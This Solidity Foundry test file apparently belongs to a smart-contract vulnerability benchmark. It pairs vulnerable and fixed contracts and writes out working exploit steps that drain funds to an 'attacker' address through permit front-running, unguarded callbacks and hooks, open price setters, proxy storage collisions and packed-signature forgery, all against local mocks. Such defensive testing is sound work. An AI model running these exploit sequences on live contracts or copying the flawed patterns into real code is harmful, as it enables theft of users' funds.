// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

// Pairs added from the detector rules (filtered Table 9): each represents the defect a rule
// flags, in the form the rule recognizes, with that defect as the only one in the contract.
import "./Helpers.sol";
import {ERC20Permit} from "@openzeppelin/contracts/token/ERC20/extensions/ERC20Permit.sol";
import {PermitVault as V1139} from "../../src/pairs/B1_1/B11_39_vul.sol";
import {PermitVault as S1139} from "../../src/pairs/B1_1/B11_39_safe.sol";
import {PaymentRouter as V1140, IERC20 as I1140} from "../../src/pairs/B1_1/B11_40_vul.sol";
import {PaymentRouter as S1140, IERC20 as SI1140} from "../../src/pairs/B1_1/B11_40_safe.sol";
import {Collectible as V1141} from "../../src/pairs/B1_1/B11_41_vul.sol";
import {Collectible as S1141} from "../../src/pairs/B1_1/B11_41_safe.sol";
import {Vault as V1142} from "../../src/pairs/B1_1/B11_42_vul.sol";
import {Vault as S1142} from "../../src/pairs/B1_1/B11_42_safe.sol";
import {Swapper as V1143, IERC20 as I1143} from "../../src/pairs/B1_1/B11_43_vul.sol";
import {Swapper as S1143, IERC20 as SI1143} from "../../src/pairs/B1_1/B11_43_safe.sol";
import {RebateHook as V1144, IERC20 as I1144} from "../../src/pairs/B1_1/B11_44_vul.sol";
import {RebateHook as S1144, IERC20 as SI1144} from "../../src/pairs/B1_1/B11_44_safe.sol";
import {Buyback as V1145, IERC20 as I1145} from "../../src/pairs/B1_1/B11_45_vul.sol";
import {Buyback as S1145, IERC20 as SI1145} from "../../src/pairs/B1_1/B11_45_safe.sol";
import {OraclePool as V1146, IERC20 as I1146, SwapRequest as R1146} from "../../src/pairs/B1_1/B11_46_vul.sol";
import {OraclePool as S1146, IERC20 as SI1146, SwapRequest as SR1146} from "../../src/pairs/B1_1/B11_46_safe.sol";
import {Market as V1147, IERC20 as I1147} from "../../src/pairs/B1_1/B11_47_vul.sol";
import {Market as S1147, IERC20 as SI1147} from "../../src/pairs/B1_1/B11_47_safe.sol";
import {Pool as V1148} from "../../src/pairs/B1_1/B11_48_vul.sol";
import {Pool as S1148} from "../../src/pairs/B1_1/B11_48_safe.sol";
import {Treasury as V1240, IAuthority as IA1240} from "../../src/pairs/B1_2/B12_40_vul.sol";
import {Treasury as S1240, IAuthority as SIA1240} from "../../src/pairs/B1_2/B12_40_safe.sol";
import {Treasury as V1241} from "../../src/pairs/B1_2/B12_41_vul.sol";
import {Treasury as S1241} from "../../src/pairs/B1_2/B12_41_safe.sol";
import {WrappedToken as V1242} from "../../src/pairs/B1_2/B12_42_vul.sol";
import {WrappedToken as S1242} from "../../src/pairs/B1_2/B12_42_safe.sol";
import {BurnableToken as V1243} from "../../src/pairs/B1_2/B12_43_vul.sol";
import {BurnableToken as S1243} from "../../src/pairs/B1_2/B12_43_safe.sol";
import {SavingsApp as V1244, IHost as IH1244, Context as C1244} from "../../src/pairs/B1_2/B12_44_vul.sol";
import {SavingsApp as S1244, IHost as SIH1244} from "../../src/pairs/B1_2/B12_44_safe.sol";
import {SimpleToken as V3206} from "../../src/pairs/B3_2/B32_06_vul.sol";
import {SimpleToken as S3206} from "../../src/pairs/B3_2/B32_06_safe.sol";
import {FeePair as V3207, IERC20 as I3207} from "../../src/pairs/B3_2/B32_07_vul.sol";
import {FeePair as S3207, IERC20 as SI3207} from "../../src/pairs/B3_2/B32_07_safe.sol";
import {Governance as G4205, AdminProxy as V4205} from "../../src/pairs/B4_2/B42_05_vul.sol";
import {Governance as SG4205, AdminProxy as S4205} from "../../src/pairs/B4_2/B42_05_safe.sol";
import {Registry as V507} from "../../src/pairs/B5/B5_07_vul.sol";
import {Registry as S507} from "../../src/pairs/B5/B5_07_safe.sol";
import {RewardDistributor as V705} from "../../src/pairs/B7/B7_05_vul.sol";
import {RewardDistributor as S705} from "../../src/pairs/B7/B7_05_safe.sol";

contract MockPermitToken is ERC20Permit {
    constructor() ERC20("Permit", "PMT") ERC20Permit("Permit") {}
    function mint(address to, uint256 amount) external { _mint(to, amount); }
}

// Uniswap-V3-like pool: calls the swapper back for what it is owed.
contract MockV3Pool {
    MockToken public token;
    constructor(MockToken t) { token = t; }
    function swap(address, int256 amount, bytes calldata data) external {
        uint256 before = token.balanceOf(address(this));
        V1143(msg.sender).uniswapV3SwapCallback(amount, 0, data);
        require(token.balanceOf(address(this)) >= before + uint256(amount), "not paid");
    }
}

// Uniswap-V4-like pool manager: calls the hook before every swap.
contract MockPoolManager {
    function swap(address hook, address swapper) external { V1144(hook).beforeSwap(swapper, ""); }
}

contract Authority40 is IA1240 {
    address public immutable owner;
    constructor(address o) { owner = o; }
    function canCall(address user, address, bytes4) external view returns (bool) { return user == owner; }
}

contract Authorizer41 {
    address public immutable owner;
    constructor(address o) { owner = o; }
    function check(address a) external view { require(a == owner, "not allowed"); }
}

// Superfluid-like host: starts every app action and stamps the context it hands over.
contract Host44 {
    bytes32 public stamp;
    function callAppAction(address app, bytes calldata callData) external returns (bool ok) {
        stamp = keccak256(abi.encode(C1244(msg.sender)));
        (ok, ) = app.call(callData);
        delete stamp;
    }
    function decodeCtx(bytes calldata ctx) external pure returns (C1244 memory) { return abi.decode(ctx, (C1244)); }
    function isCtxValid(bytes calldata ctx) external view returns (bool) { return stamp != bytes32(0) && keccak256(ctx) == stamp; }
}

contract DetectorTest is ACTest {
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }

    // ---- B11_39: permit + transferFrom credit the caller, not the signer of the permit ----
    function _sig39(MockPermitToken t, uint256 pk, address owner, address spender, uint256 value) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 h = keccak256(abi.encode(keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)"), owner, spender, value, t.nonces(owner), block.timestamp + 1));
        (v, r, s) = vm.sign(pk, keccak256(abi.encodePacked("\x19\x01", t.DOMAIN_SEPARATOR(), h)));
    }
    function _d39(bool safe) internal returns (address v, MockPermitToken t, address victim, uint256 pk) {
        t = new MockPermitToken(); (victim, pk) = makeAddrAndKey("victim"); t.mint(victim, 100);
        v = safe ? address(new S1139(address(t))) : address(new V1139(address(t)));
    }
    function _a39(bool safe) internal returns (bool) {
        (address v, MockPermitToken t, address victim, uint256 pk) = _d39(safe);
        (uint8 sv, bytes32 r, bytes32 s) = _sig39(t, pk, victim, v, 100); // the victim's signed permit, visible before inclusion
        vm.startPrank(attacker);
        bool ok = _call(v, abi.encodeWithSignature("depositWithPermit(address,uint256,uint256,uint8,bytes32,bytes32)", victim, 100, block.timestamp + 1, sv, r, s))
            && _call(v, abi.encodeWithSignature("withdraw(uint256)", 100));
        vm.stopPrank();
        return ok && t.balanceOf(attacker) == 100;
    }
    function _l39(bool safe) internal {
        (address v, MockPermitToken t, address victim, uint256 pk) = _d39(safe);
        (uint8 sv, bytes32 r, bytes32 s) = _sig39(t, pk, victim, v, 100);
        vm.startPrank(victim); V1139(v).depositWithPermit(victim, 100, block.timestamp + 1, sv, r, s); V1139(v).withdraw(60); vm.stopPrank();
        assertEq(t.balanceOf(victim), 60);
    }
    function test_B11_39_exploit_vul() public { assertTrue(_a39(false)); }
    function test_B11_39_exploit_safe() public { assertFalse(_a39(true)); }
    function test_B11_39_legit_vul() public { _l39(false); }
    function test_B11_39_legit_safe() public { _l39(true); }

    // ---- B11_40: pay(from, to, amount) moves tokens of any payer who approved the router ----
    function _d40(bool safe) internal returns (address r, MockToken t) {
        t = new MockToken(); r = safe ? address(new S1140(SI1140(address(t)))) : address(new V1140(I1140(address(t))));
        t.mint(alice, 100); vm.prank(alice); t.approve(r, 100);
    }
    function _a40(bool safe) internal returns (bool) {
        (address r, MockToken t) = _d40(safe);
        vm.prank(attacker);
        return _call(r, abi.encodeWithSignature("pay(address,address,uint256)", alice, attacker, 100)) && t.balanceOf(attacker) == 100;
    }
    function _l40(bool safe) internal { (address r, MockToken t) = _d40(safe); vm.prank(alice); V1140(r).pay(alice, bob, 40); assertEq(t.balanceOf(bob), 40); }
    function test_B11_40_exploit_vul() public { assertTrue(_a40(false)); }
    function test_B11_40_exploit_safe() public { assertFalse(_a40(true)); }
    function test_B11_40_legit_vul() public { _l40(false); }
    function test_B11_40_legit_safe() public { _l40(true); }

    // ---- B11_41: ERC-721 _transfer checks the owner but not the caller's approval ----
    function _d41(bool safe) internal returns (address c) {
        vm.prank(alice); c = safe ? address(new S1141()) : address(new V1141());
        vm.prank(alice); V1141(c).mint(alice, 1);
    }
    function _a41(bool safe) internal returns (bool) {
        address c = _d41(safe);
        vm.prank(attacker);
        return _call(c, abi.encodeWithSignature("transferFrom(address,address,uint256)", alice, attacker, 1)) && V1141(c).ownerOf(1) == attacker;
    }
    function _l41(bool safe) internal { address c = _d41(safe); vm.prank(alice); V1141(c).approve(bob, 1); vm.prank(bob); V1141(c).transferFrom(alice, bob, 1); assertEq(V1141(c).ownerOf(1), bob); }
    function test_B11_41_exploit_vul() public { assertTrue(_a41(false)); }
    function test_B11_41_exploit_safe() public { assertFalse(_a41(true)); }
    function test_B11_41_legit_vul() public { _l41(false); }
    function test_B11_41_legit_safe() public { _l41(true); }

    // ---- B11_42: close(address) reaches selfdestruct with a caller-chosen beneficiary ----
    function _d42(bool safe) internal returns (address v) { vm.prank(alice); v = safe ? address(new S1142{value: 3 ether}()) : address(new V1142{value: 3 ether}()); }
    function _a42(bool safe) internal returns (bool) { address v = _d42(safe); vm.prank(attacker); return _call(v, abi.encodeWithSignature("close(address)", attacker)) && attacker.balance == 3 ether; }
    function _l42(bool safe) internal { address v = _d42(safe); vm.prank(alice); V1142(payable(v)).close(payable(bob)); assertEq(bob.balance, 3 ether); }
    function test_B11_42_exploit_vul() public { assertTrue(_a42(false)); }
    function test_B11_42_exploit_safe() public { assertFalse(_a42(true)); }
    function test_B11_42_legit_vul() public { _l42(false); }
    function test_B11_42_legit_safe() public { _l42(true); }

    // ---- B11_43: uniswapV3SwapCallback pays whoever calls it ----
    function _d43(bool safe) internal returns (address w, MockToken t, MockV3Pool p) {
        t = new MockToken(); p = new MockV3Pool(t);
        vm.prank(alice); w = safe ? address(new S1143(address(p), SI1143(address(t)))) : address(new V1143(address(p), I1143(address(t))));
        t.mint(w, 100);
    }
    function _a43(bool safe) internal returns (bool) {
        (address w, MockToken t,) = _d43(safe);
        vm.prank(attacker);
        return _call(w, abi.encodeWithSignature("uniswapV3SwapCallback(int256,int256,bytes)", int256(100), int256(0), "")) && t.balanceOf(attacker) == 100;
    }
    function _l43(bool safe) internal { (address w, MockToken t, MockV3Pool p) = _d43(safe); vm.prank(alice); V1143(w).swap(30); assertEq(t.balanceOf(address(p)), 30); }
    function test_B11_43_exploit_vul() public { assertTrue(_a43(false)); }
    function test_B11_43_exploit_safe() public { assertFalse(_a43(true)); }
    function test_B11_43_legit_vul() public { _l43(false); }
    function test_B11_43_legit_safe() public { _l43(true); }

    // ---- B11_44: the beforeSwap hook pays a rebate to anyone who calls it ----
    function _d44(bool safe) internal returns (address h, MockToken t, MockPoolManager m) {
        t = new MockToken(); m = new MockPoolManager();
        h = safe ? address(new S1144(address(m), SI1144(address(t)))) : address(new V1144(address(m), I1144(address(t))));
        t.mint(h, 5e18);
    }
    function _a44(bool safe) internal returns (bool ok) {
        (address h, MockToken t,) = _d44(safe);
        vm.startPrank(attacker);
        ok = true;
        for (uint256 i = 0; i < 5; i++) ok = ok && _call(h, abi.encodeWithSignature("beforeSwap(address,bytes)", attacker, ""));
        vm.stopPrank();
        return ok && t.balanceOf(attacker) == 5e18;
    }
    function _l44(bool safe) internal { (address h, MockToken t, MockPoolManager m) = _d44(safe); vm.prank(bob); m.swap(h, bob); assertEq(t.balanceOf(bob), 1e18); }
    function test_B11_44_exploit_vul() public { assertTrue(_a44(false)); }
    function test_B11_44_exploit_safe() public { assertFalse(_a44(true)); }
    function test_B11_44_legit_vul() public { _l44(false); }
    function test_B11_44_legit_safe() public { _l44(true); }

    // ---- B11_45: setAssetPrice is unrestricted and drives the buyback payout ----
    function _d45(bool safe) internal returns (address b, MockToken t) {
        t = new MockToken();
        vm.prank(alice); b = safe ? address(new S1145{value: 10 ether}(SI1145(address(t)), 1 gwei)) : address(new V1145{value: 10 ether}(I1145(address(t)), 1 gwei));
    }
    function _a45(bool safe) internal returns (bool) {
        (address b, MockToken t) = _d45(safe);
        t.mint(attacker, 1);
        vm.startPrank(attacker);
        t.approve(b, 1);
        bool ok = _call(b, abi.encodeWithSignature("setAssetPrice(uint256)", 10 ether)) && _call(b, abi.encodeWithSignature("sell(uint256)", 1));
        vm.stopPrank();
        return ok && attacker.balance == 10 ether;
    }
    function _l45(bool safe) internal { (address b, MockToken t) = _d45(safe); vm.prank(alice); V1145(payable(b)).setAssetPrice(1 ether); t.mint(bob, 2); vm.startPrank(bob); t.approve(b, 2); V1145(payable(b)).sell(2); vm.stopPrank(); assertEq(bob.balance, 2 ether); }
    function test_B11_45_exploit_vul() public { assertTrue(_a45(false)); }
    function test_B11_45_exploit_safe() public { assertFalse(_a45(true)); }
    function test_B11_45_legit_vul() public { _l45(false); }
    function test_B11_45_legit_safe() public { _l45(true); }

    // ---- B11_46: the swap hook updates the oracle for any caller ----
    address internal vault46 = makeAddr("vault46");
    function _d46(bool safe) internal returns (address p, MockToken t) {
        t = new MockToken();
        p = safe ? address(new S1146{value: 10 ether}(vault46, SI1146(address(t)))) : address(new V1146{value: 10 ether}(vault46, I1146(address(t))));
    }
    function _a46(bool safe) internal returns (bool) {
        (address p, MockToken t) = _d46(safe);
        t.mint(attacker, 1);
        vm.startPrank(attacker);
        t.approve(p, 1);
        bool ok = _call(p, abi.encodeWithSignature("onSwap((uint256,uint256),uint256,uint256)", R1146(1, 1), 1, 10 ether)) && _call(p, abi.encodeWithSignature("redeem(uint256)", 1));
        vm.stopPrank();
        return ok && attacker.balance == 10 ether;
    }
    function _l46(bool safe) internal { (address p, MockToken t) = _d46(safe); vm.prank(vault46); V1146(payable(p)).onSwap(R1146(1, 5), 1, 2); t.mint(bob, 3); vm.startPrank(bob); t.approve(p, 3); V1146(payable(p)).redeem(3); vm.stopPrank(); assertEq(bob.balance, 6); }
    function test_B11_46_exploit_vul() public { assertTrue(_a46(false)); }
    function test_B11_46_exploit_safe() public { assertFalse(_a46(true)); }
    function test_B11_46_legit_vul() public { _l46(false); }
    function test_B11_46_legit_safe() public { _l46(true); }

    // ---- B11_47: sweepToken sends stray tokens to any caller ----
    function _d47(bool safe) internal returns (address m, MockToken stray) {
        MockToken u = new MockToken(); stray = new MockToken();
        vm.prank(alice); m = safe ? address(new S1147(SI1147(address(u)))) : address(new V1147(I1147(address(u))));
        stray.mint(m, 50); // sent to the market by mistake
    }
    function _a47(bool safe) internal returns (bool) { (address m, MockToken s) = _d47(safe); vm.prank(attacker); return _call(m, abi.encodeWithSignature("sweepToken(address)", address(s))) && s.balanceOf(attacker) == 50; }
    function _l47(bool safe) internal { (address m, MockToken s) = _d47(safe); vm.prank(alice); V1147(m).sweepToken(I1147(address(s))); assertEq(s.balanceOf(alice), 50); }
    function test_B11_47_exploit_vul() public { assertTrue(_a47(false)); }
    function test_B11_47_exploit_safe() public { assertFalse(_a47(true)); }
    function test_B11_47_legit_vul() public { _l47(false); }
    function test_B11_47_legit_safe() public { _l47(true); }

    // ---- B11_48: setMultipleAllowances lets anyone approve themselves on the pool's tokens ----
    function _d48(bool safe) internal returns (address p, MockToken t) {
        t = new MockToken(); vm.prank(alice); p = safe ? address(new S1148()) : address(new V1148()); t.mint(p, 100);
    }
    function _one(address a) internal pure returns (address[] memory r) { r = new address[](1); r[0] = a; }
    function _oneU(uint256 a) internal pure returns (uint256[] memory r) { r = new uint256[](1); r[0] = a; }
    function _a48(bool safe) internal returns (bool) {
        (address p, MockToken t) = _d48(safe);
        vm.startPrank(attacker);
        bool ok = _call(p, abi.encodeWithSignature("setMultipleAllowances(address,address[],uint256[])", attacker, _one(address(t)), _oneU(100)))
            && _call(address(t), abi.encodeWithSignature("transferFrom(address,address,uint256)", p, attacker, 100));
        vm.stopPrank();
        return ok && t.balanceOf(attacker) == 100;
    }
    function _l48(bool safe) internal { (address p, MockToken t) = _d48(safe); vm.prank(alice); V1148(p).setMultipleAllowances(bob, _one(address(t)), _oneU(40)); vm.prank(bob); t.transferFrom(p, bob, 40); assertEq(t.balanceOf(bob), 40); }
    function test_B11_48_exploit_vul() public { assertTrue(_a48(false)); }
    function test_B11_48_exploit_safe() public { assertFalse(_a48(true)); }
    function test_B11_48_legit_vul() public { _l48(false); }
    function test_B11_48_legit_safe() public { _l48(true); }

    // ---- B12_40: the authority's answer is ignored ----
    function _d40b(bool safe) internal returns (address t) {
        Authority40 a = new Authority40(alice);
        t = safe ? address(new S1240{value: 3 ether}(SIA1240(address(a)))) : address(new V1240{value: 3 ether}(IA1240(address(a))));
    }
    function _a1240(bool safe) internal returns (bool) { address t = _d40b(safe); vm.prank(attacker); return _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)) && attacker.balance == 3 ether; }
    function _l1240(bool safe) internal { address t = _d40b(safe); vm.prank(alice); V1240(payable(t)).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }
    function test_B12_40_exploit_vul() public { assertTrue(_a1240(false)); }
    function test_B12_40_exploit_safe() public { assertFalse(_a1240(true)); }
    function test_B12_40_legit_vul() public { _l1240(false); }
    function test_B12_40_legit_safe() public { _l1240(true); }

    // ---- B12_41: the authorizer's revert is ignored (low-level call result unused) ----
    function _d41b(bool safe) internal returns (address t) {
        Authorizer41 a = new Authorizer41(alice);
        t = safe ? address(new S1241{value: 3 ether}(address(a))) : address(new V1241{value: 3 ether}(address(a)));
    }
    function _a1241(bool safe) internal returns (bool) { address t = _d41b(safe); vm.prank(attacker); return _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)) && attacker.balance == 3 ether; }
    function _l1241(bool safe) internal { address t = _d41b(safe); vm.prank(alice); V1241(payable(t)).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }
    function test_B12_41_exploit_vul() public { assertTrue(_a1241(false)); }
    function test_B12_41_exploit_safe() public { assertFalse(_a1241(true)); }
    function test_B12_41_legit_vul() public { _l1241(false); }
    function test_B12_41_legit_safe() public { _l1241(true); }

    // ---- B12_42: transferFrom spends the allowance of the (sender, recipient) pair ----
    function _d42b(bool safe) internal returns (address t) {
        vm.prank(alice); t = safe ? address(new S1242(100)) : address(new V1242(100));
        vm.prank(alice); V1242(t).approve(bob, 100); // alice lets bob (an exchange) spend her tokens
    }
    function _a1242(bool safe) internal returns (bool) {
        address t = _d42b(safe);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("transferFrom(address,address,uint256)", alice, bob, 1))
            && _call(t, abi.encodeWithSignature("transferFrom(address,address,uint256)", alice, attacker, 99));
        vm.stopPrank();
        return ok && V1242(t).balanceOf(attacker) == 99;
    }
    function _l1242(bool safe) internal { address t = _d42b(safe); vm.prank(bob); V1242(t).transferFrom(alice, bob, 50); assertEq(V1242(t).balanceOf(bob), 50); assertEq(V1242(t).allowance(alice, bob), 50); }
    function test_B12_42_exploit_vul() public { assertTrue(_a1242(false)); }
    function test_B12_42_exploit_safe() public { assertFalse(_a1242(true)); }
    function test_B12_42_legit_vul() public { _l1242(false); }
    function test_B12_42_legit_safe() public { _l1242(true); }

    // ---- B12_43: burnFrom reads the allowance with the indices swapped ----
    function _d43b(bool safe) internal returns (address t) { vm.prank(alice); t = safe ? address(new S1243(100)) : address(new V1243(100)); }
    function _a1243(bool safe) internal returns (bool) {
        address t = _d43b(safe);
        vm.startPrank(attacker);
        bool ok = _call(t, abi.encodeWithSignature("approve(address,uint256)", alice, 100)) // the attacker approves the victim
            && _call(t, abi.encodeWithSignature("burnFrom(address,uint256)", alice, 100));
        vm.stopPrank();
        return ok && V1243(t).balanceOf(alice) == 0;
    }
    function test_B12_43_exploit_vul() public { assertTrue(_a1243(false)); }
    function test_B12_43_exploit_safe() public { assertFalse(_a1243(true)); }
    // legit on vul: the swapped indices also reject the burn alice authorized; ordinary transfers work
    function test_B12_43_legit_vul() public {
        address t = _d43b(false);
        vm.prank(alice); V1243(t).approve(bob, 10);
        vm.prank(bob); vm.expectRevert(bytes("burn amount exceeds allowance")); V1243(t).burnFrom(alice, 10);
        vm.prank(alice); V1243(t).transfer(bob, 10); assertEq(V1243(t).balanceOf(bob), 10);
    }
    function test_B12_43_legit_safe() public { address t = _d43b(true); vm.prank(alice); S1243(t).approve(bob, 10); vm.prank(bob); S1243(t).burnFrom(alice, 10); assertEq(S1243(t).balanceOf(alice), 90); }

    // ---- B12_44: the app trusts the sender decoded from a context it does not validate ----
    function _d44b(bool safe) internal returns (address app, Host44 h) {
        h = new Host44();
        app = safe ? address(new S1244(SIH1244(address(h)))) : address(new V1244(IH1244(address(h))));
        vm.prank(alice); V1244(app).deposit{value: 3 ether}();
    }
    function _a1244(bool safe) internal returns (bool) {
        (address app, Host44 h) = _d44b(safe);
        bytes memory forged = abi.encode(C1244(alice));
        vm.prank(attacker);
        bool ok = h.callAppAction(app, abi.encodeWithSignature("withdraw(address,uint256,bytes)", attacker, 3 ether, forged));
        return ok && attacker.balance == 3 ether;
    }
    function _l1244(bool safe) internal {
        (address app, Host44 h) = _d44b(safe);
        vm.prank(alice);
        assertTrue(h.callAppAction(app, abi.encodeWithSignature("withdraw(address,uint256,bytes)", bob, 1 ether, abi.encode(C1244(alice)))));
        assertEq(bob.balance, 1 ether);
    }
    function test_B12_44_exploit_vul() public { assertTrue(_a1244(false)); }
    function test_B12_44_exploit_safe() public { assertFalse(_a1244(true)); }
    function test_B12_44_legit_vul() public { _l1244(false); }
    function test_B12_44_legit_safe() public { _l1244(true); }

    // ---- B32_06: the internal _transfer routine is declared public ----
    function _d3206(bool safe) internal returns (address t) { vm.prank(alice); t = safe ? address(new S3206(100)) : address(new V3206(100)); }
    function _a3206(bool safe) internal returns (bool) { address t = _d3206(safe); vm.prank(attacker); return _call(t, abi.encodeWithSignature("_transfer(address,address,uint256)", alice, attacker, 100)) && V3206(t).balanceOf(attacker) == 100; }
    function _l3206(bool safe) internal { address t = _d3206(safe); vm.prank(alice); V3206(t).transfer(bob, 10); assertEq(V3206(t).balanceOf(bob), 10); }
    function test_B32_06_exploit_vul() public { assertTrue(_a3206(false)); }
    function test_B32_06_exploit_safe() public { assertFalse(_a3206(true)); }
    function test_B32_06_legit_vul() public { _l3206(false); }
    function test_B32_06_legit_safe() public { _l3206(true); }

    // ---- B32_07: the internal fee-transfer routine is declared public ----
    address internal fees = makeAddr("fees");
    function _d3207(bool safe) internal returns (address p, MockToken t) {
        t = new MockToken();
        p = safe ? address(new S3207(SI3207(address(t)), fees)) : address(new V3207(I3207(address(t)), fees));
        t.mint(bob, 100); vm.startPrank(bob); t.approve(p, 100); V3207(p).deposit(100); vm.stopPrank();
    }
    function _a3207(bool safe) internal returns (bool) {
        (address p, MockToken t) = _d3207(safe);
        vm.prank(attacker);
        return _call(p, abi.encodeWithSignature("_transferFeesSupportingTaxTokens(address,uint256)", address(t), 99)) && t.balanceOf(p) == 0;
    }
    function _l3207(bool safe) internal { (address p, MockToken t) = _d3207(safe); vm.prank(bob); V3207(p).withdraw(99); assertEq(t.balanceOf(bob), 99); assertEq(t.balanceOf(fees), 1); }
    function test_B32_07_exploit_vul() public { assertTrue(_a3207(false)); }
    function test_B32_07_exploit_safe() public { assertFalse(_a3207(true)); }
    function test_B32_07_legit_vul() public { _l3207(false); }
    function test_B32_07_legit_safe() public { _l3207(true); }

    // ---- B42_05: the proxy's admin variable overlaps the logic's initializer flags ----
    function _admin42() internal returns (address a) {
        a = makeAddr("proxyAdmin");
        require((uint160(a) >> 8) & 0xff != 0, "pick an admin whose second byte is non-zero"); // ~255/256 of addresses
    }
    function _d4205(bool safe) internal returns (address p) {
        bytes memory init = abi.encodeWithSignature("initialize(address)", alice);
        p = safe ? address(new S4205(address(new SG4205()), _admin42(), init))
                 : address(new V4205(address(new G4205()), _admin42(), init));
        vm.deal(p, 3 ether); // funds held by the proxy (the governance treasury)
    }
    function _a4205(bool safe) internal returns (bool) {
        address p = _d4205(safe);
        vm.startPrank(attacker);
        bool ok = _call(p, abi.encodeWithSignature("initialize(address)", attacker)) && _call(p, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether));
        vm.stopPrank();
        return ok && attacker.balance == 3 ether;
    }
    function _l4205(bool safe) internal { address p = _d4205(safe); assertEq(G4205(payable(p)).guardian(), alice); vm.prank(alice); G4205(payable(p)).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); }
    function test_B42_05_exploit_vul() public { assertTrue(_a4205(false)); }
    function test_B42_05_exploit_safe() public { assertFalse(_a4205(true)); }
    function test_B42_05_legit_vul() public { _l4205(false); }
    function test_B42_05_legit_safe() public { _l4205(true); }

    // ---- B5_07: abi.encodePacked of two arrays lets a signed list be re-split ----
    function _sig507(address reg, bool safe, uint256 pk, address[] memory admins, address[] memory users) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 h = safe ? keccak256(abi.encode(block.chainid, reg, admins, users)) : keccak256(abi.encodePacked(block.chainid, reg, admins, users));
        (v, r, s) = vm.sign(pk, h);
    }
    function _d507(bool safe) internal returns (address reg, uint256 pk) {
        address signer; (signer, pk) = makeAddrAndKey("signer");
        reg = safe ? address(new S507{value: 3 ether}(signer)) : address(new V507{value: 3 ether}(signer));
    }
    function _a507(bool safe) internal returns (bool) {
        (address reg, uint256 pk) = _d507(safe);
        (uint8 v, bytes32 r, bytes32 s) = _sig507(reg, safe, pk, _one(bob), _one(attacker)); // signed: admins [bob], users [attacker]
        address[] memory forgedAdmins = new address[](2); forgedAdmins[0] = bob; forgedAdmins[1] = attacker;
        vm.startPrank(attacker);
        bool ok = _call(reg, abi.encodeWithSignature("addUsers(address[],address[],uint8,bytes32,bytes32)", forgedAdmins, new address[](0), v, r, s))
            && _call(reg, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether));
        vm.stopPrank();
        return ok && attacker.balance == 3 ether;
    }
    function _l507(bool safe) internal {
        (address reg, uint256 pk) = _d507(safe);
        (uint8 v, bytes32 r, bytes32 s) = _sig507(reg, safe, pk, _one(bob), _one(attacker));
        V507(payable(reg)).addUsers(_one(bob), _one(attacker), v, r, s);
        vm.prank(bob); V507(payable(reg)).withdraw(payable(bob), 1 ether);
        assertEq(bob.balance, 1 ether); assertFalse(V507(payable(reg)).isAdmin(attacker));
    }
    function test_B5_07_exploit_vul() public { assertTrue(_a507(false)); }
    function test_B5_07_exploit_safe() public { assertFalse(_a507(true)); }
    function test_B5_07_legit_vul() public { _l507(false); }
    function test_B5_07_legit_safe() public { _l507(true); }

    // ---- B7_05: the owner's reward loop, with a state write per staker, exceeds the block gas limit ----
    function _fill705(address t, uint256 n) internal { for (uint256 i = 0; i < n; i++) { vm.prank(address(uint160(0x500000 + i))); V705(payable(t)).join(); } }
    function _d705(bool safe) internal returns (address t) { vm.prank(alice); t = safe ? address(new S705{value: 1 ether}()) : address(new V705{value: 1 ether}()); }
    function _a705(bool safe) internal returns (bool blocked) {
        address t = _d705(safe);
        _fill705(t, 2000);
        vm.prank(alice);
        (bool ok,) = t.call{gas: 30_000_000}(abi.encodeWithSignature("distribute(uint256)", 1));
        blocked = !ok;
    }
    function _l705(bool safe) internal {
        address t = _d705(safe);
        _fill705(t, 3);
        vm.prank(alice); V705(payable(t)).distribute(1000);
        address s = address(uint160(0x500000));
        vm.prank(s); V705(payable(t)).claim();
        assertEq(s.balance, 1000);
    }
    function test_B7_05_exploit_vul() public { assertTrue(_a705(false)); }
    function test_B7_05_exploit_safe() public { assertFalse(_a705(true)); }
    function test_B7_05_legit_vul() public { _l705(false); }
    function test_B7_05_legit_safe() public { _l705(true); }
}
